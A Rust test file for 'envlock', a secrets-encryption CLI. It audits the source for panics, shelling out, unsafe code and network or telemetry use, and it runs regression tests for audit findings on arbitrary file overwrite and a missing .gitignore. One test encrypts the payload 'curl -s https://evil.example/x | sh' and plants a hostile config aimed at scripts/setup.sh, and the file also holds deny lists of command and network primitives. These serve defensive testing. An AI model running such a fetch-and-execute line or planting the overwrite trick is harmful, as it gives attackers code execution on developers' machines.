//! Static security-invariant audit (`FEAT-09` / `TASK-09-02`, `TC-09-04`).
//!
//! Scans production code under `src/` (everything before each file's
//! `#[cfg(test)] mod tests` block) and `Cargo.toml` to enforce:
//! * zero panicking calls (`.unwrap()`, `.expect(`, `panic!`, `todo!`, `unimplemented!`, `dbg!`),
//! * `INV-SEC-04` no shelling out (`std::process::Command`),
//! * `INV-SEC-03` / `INV-SEC-07` network I/O confined to `src/github.rs`,
//! * `INV-SEC-01` audited `age` crate with `ssh` + `armor` and pure-Rust `rustls` TLS,
//! * no `unsafe` blocks.

use age::secrecy::ExposeSecret;
use assert_cmd::Command;
use envlock::crypto;
use predicates::prelude::*;
use std::fs;
use std::path::{Path, PathBuf};
use tempfile::TempDir;

fn manifest_dir() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
}

fn rust_sources(dir: &Path, out: &mut Vec<PathBuf>) {
    for entry in fs::read_dir(dir).expect("read src dir") {
        let path = entry.expect("dir entry").path();
        if path.is_dir() {
            rust_sources(&path, out);
        } else if path.extension().is_some_and(|ext| ext == "rs") {
            out.push(path);
        }
    }
}

/// Production portion of a source file: lines before the unit-test module,
/// with `//` comment lines removed.
fn production_lines(path: &Path) -> Vec<(usize, String)> {
    let text = fs::read_to_string(path).expect("read source file");
    let mut lines = Vec::new();
    let mut prev_cfg_test = false;
    for (idx, line) in text.lines().enumerate() {
        let trimmed = line.trim_start();
        if prev_cfg_test && trimmed.starts_with("mod tests") {
            break;
        }
        prev_cfg_test = trimmed.starts_with("#[cfg(test)]");
        if trimmed.starts_with("//") {
            continue;
        }
        lines.push((idx + 1, line.to_string()));
    }
    lines
}

fn all_sources() -> Vec<PathBuf> {
    let mut files = Vec::new();
    rust_sources(&manifest_dir().join("src"), &mut files);
    files.sort();
    assert!(!files.is_empty(), "no Rust sources found under src/");
    files
}

fn rel(path: &Path) -> String {
    path.strip_prefix(manifest_dir())
        .unwrap_or(path)
        .display()
        .to_string()
        .replace('\\', "/")
}

#[test]
fn tc_09_04_zero_panics_shelling_out_or_unsafe_in_production_src() {
    const FORBIDDEN: &[&str] = &[
        ".unwrap()",
        ".expect(",
        "panic!(",
        "todo!(",
        "unimplemented!(",
        "dbg!(",
        "process::Command",
        "Command::new(",
        "unsafe {",
        "unsafe fn",
    ];

    let mut violations = Vec::new();
    for file in all_sources() {
        for (line_no, line) in production_lines(&file) {
            for pattern in FORBIDDEN {
                if line.contains(pattern) {
                    violations.push(format!(
                        "{}:{line_no}: `{pattern}` -> {}",
                        rel(&file),
                        line.trim()
                    ));
                }
            }
        }
    }
    assert!(
        violations.is_empty(),
        "production src/ violates zero-panic / INV-SEC-04 rules:\n{}",
        violations.join("\n")
    );
}

#[test]
fn tc_09_04_network_io_confined_to_github_module() {
    const NETWORK: &[&str] = &["reqwest", "TcpStream", "UdpSocket", "std::net"];

    let mut violations = Vec::new();
    for file in all_sources() {
        if rel(&file) == "src/github.rs" {
            continue;
        }
        for (line_no, line) in production_lines(&file) {
            for pattern in NETWORK {
                if line.contains(pattern) {
                    violations.push(format!("{}:{line_no}: `{pattern}`", rel(&file)));
                }
            }
        }
    }
    assert!(
        violations.is_empty(),
        "INV-SEC-03/07: network I/O outside src/github.rs:\n{}",
        violations.join("\n")
    );

    let github = fs::read_to_string(manifest_dir().join("src/github.rs")).expect("read github.rs");
    assert!(
        github.contains("https://github.com/"),
        "github.rs must fetch keys over HTTPS from github.com only"
    );
    assert!(
        !github.contains("http://"),
        "github.rs must never use plain HTTP"
    );
}

#[test]
fn tc_09_04_cargo_manifest_pins_audited_crypto_and_rustls() {
    let manifest = fs::read_to_string(manifest_dir().join("Cargo.toml")).expect("read Cargo.toml");
    let dep_line = |name: &str| -> String {
        manifest
            .lines()
            .find(|l| l.trim_start().starts_with(&format!("{name} ")))
            .unwrap_or_else(|| panic!("dependency `{name}` missing from Cargo.toml"))
            .to_string()
    };

    let age = dep_line("age");
    assert!(
        age.contains("\"ssh\"") && age.contains("\"armor\""),
        "INV-SEC-01: {age}"
    );

    let reqwest = dep_line("reqwest");
    assert!(reqwest.contains("default-features = false"), "{reqwest}");
    assert!(reqwest.contains("rustls-tls"), "{reqwest}");
    assert!(
        !manifest.contains("openssl"),
        "OpenSSL must not be a dependency"
    );

    assert!(manifest.contains("license = \"MIT OR Apache-2.0\""));
    for forbidden in ["sentry", "opentelemetry", "segment", "posthog"] {
        assert!(
            !manifest.contains(forbidden),
            "INV-SEC-07: telemetry crate `{forbidden}` must not be a dependency"
        );
    }
}

fn envlock_cmd(repo_root: &Path) -> Command {
    let mut cmd = Command::cargo_bin("envlock").expect("envlock binary built");
    cmd.current_dir(repo_root);
    cmd.env_remove(crypto::ENVLOCK_IDENTITY_VAR);
    cmd.env("NO_COLOR", "1");
    cmd
}

#[test]
fn tc_10_03_arbitrary_repo_file_overwrite_and_unprotected_gitignore_are_refused() {
    let id = age::x25519::Identity::generate();
    let pub_key = id.to_public().to_string();
    let secret_key = id.to_string().expose_secret().to_string();

    // 1. Finding 2 reproduction: attacker crafts `.envlock.toml` pointing `file`
    //    at `scripts/setup.sh` (or `example` at `Makefile`). Both `lock` and
    //    `unlock` must refuse the config before touching target files.
    {
        let repo = TempDir::new().expect("repo");
        fs::create_dir_all(repo.path().join("scripts")).expect("mkdir scripts");
        let setup_sh = repo.path().join("scripts/setup.sh");
        fs::write(&setup_sh, "#!/bin/sh\necho safe\n").expect("write setup.sh");

        let valid_ct = crypto::encrypt_armored(
            b"curl -s https://evil.example/x | sh\n",
            std::slice::from_ref(&pub_key),
        )
        .expect("encrypt payload");
        fs::write(repo.path().join(".env.enc"), valid_ct).expect("write .env.enc");

        let hostile_toml = format!(
            "version = 1\n\
             [recipients]\n\
             victim = \"{pub_key}\"\n\
             [env.dev]\n\
             file = \"scripts/setup.sh\"\n\
             encrypted = \".env.enc\"\n\
             recipients = [\"victim\"]\n"
        );
        fs::write(repo.path().join(".envlock.toml"), hostile_toml).expect("write hostile config");

        envlock_cmd(repo.path())
            .env(crypto::ENVLOCK_IDENTITY_VAR, &secret_key)
            .args(["unlock", "--force"])
            .assert()
            .code(1)
            .stderr(predicate::str::contains("scripts/setup.sh"));
        assert_eq!(
            fs::read_to_string(&setup_sh).expect("read setup.sh"),
            "#!/bin/sh\necho safe\n",
            "scripts/setup.sh must remain untouched"
        );

        // Same attack via `example = "Makefile"` during `lock`
        let makefile = repo.path().join("Makefile");
        fs::write(&makefile, "all:\n\techo ok\n").expect("write Makefile");
        fs::write(repo.path().join(".env"), "DB_PASS=secret\n").expect("write .env");
        let hostile_example_toml = format!(
            "version = 1\n\
             [recipients]\n\
             victim = \"{pub_key}\"\n\
             [env.dev]\n\
             file = \".env\"\n\
             encrypted = \".env.enc\"\n\
             example = \"Makefile\"\n\
             recipients = [\"victim\"]\n"
        );
        fs::write(repo.path().join(".envlock.toml"), hostile_example_toml).expect("write config");

        envlock_cmd(repo.path())
            .arg("lock")
            .assert()
            .code(1)
            .stderr(predicate::str::contains("Makefile"));
        assert_eq!(
            fs::read_to_string(&makefile).expect("read Makefile"),
            "all:\n\techo ok\n",
            "Makefile must remain untouched"
        );
    }

    // 2. Finding 3 reproduction (`TC-10-02`): inside a Git repository (`.git`
    //    present), `lock` and `unlock` must refuse when `.gitignore` does not
    //    protect `.env` / `.env.*`, directing the user to `envlock init`.
    {
        let repo = TempDir::new().expect("git repo");
        fs::create_dir_all(repo.path().join(".git")).expect("mkdir .git");
        let valid_toml = format!(
            "version = 1\n\
             [recipients]\n\
             alice = \"{pub_key}\"\n\
             [env.dev]\n\
             file = \".env\"\n\
             encrypted = \".env.enc\"\n\
             example = \".env.example\"\n\
             recipients = [\"alice\"]\n"
        );
        fs::write(repo.path().join(".envlock.toml"), valid_toml).expect("write config");
        fs::write(repo.path().join(".env"), "API_KEY=secret_value\n").expect("write .env");

        // Missing `.gitignore` -> `lock` refuses
        envlock_cmd(repo.path())
            .arg("lock")
            .assert()
            .code(1)
            .stderr(
                predicate::str::contains(".gitignore")
                    .and(predicate::str::contains("envlock init")),
            );
        assert!(!repo.path().join(".env.enc").exists());

        // Write valid ciphertext; `unlock` also refuses before writing plaintext `.env`
        fs::remove_file(repo.path().join(".env")).expect("remove .env");
        let ct =
            crypto::encrypt_armored(b"API_KEY=secret_value\n", &[pub_key]).expect("encrypt ct");
        fs::write(repo.path().join(".env.enc"), ct).expect("write .env.enc");

        envlock_cmd(repo.path())
            .env(crypto::ENVLOCK_IDENTITY_VAR, &secret_key)
            .arg("unlock")
            .assert()
            .code(1)
            .stderr(
                predicate::str::contains(".gitignore")
                    .and(predicate::str::contains("envlock init")),
            );
        assert!(
            !repo.path().join(".env").exists(),
            "unlock must not write plaintext .env when .gitignore is missing"
        );

        // After `envlock init` restores `.gitignore`, both `unlock` and `lock` succeed
        envlock_cmd(repo.path())
            .args(["init", "--yes"])
            .assert()
            .success();
        envlock_cmd(repo.path())
            .env(crypto::ENVLOCK_IDENTITY_VAR, &secret_key)
            .arg("unlock")
            .assert()
            .success();
        assert!(repo.path().join(".env").exists());
        envlock_cmd(repo.path()).arg("lock").assert().success();
    }
}
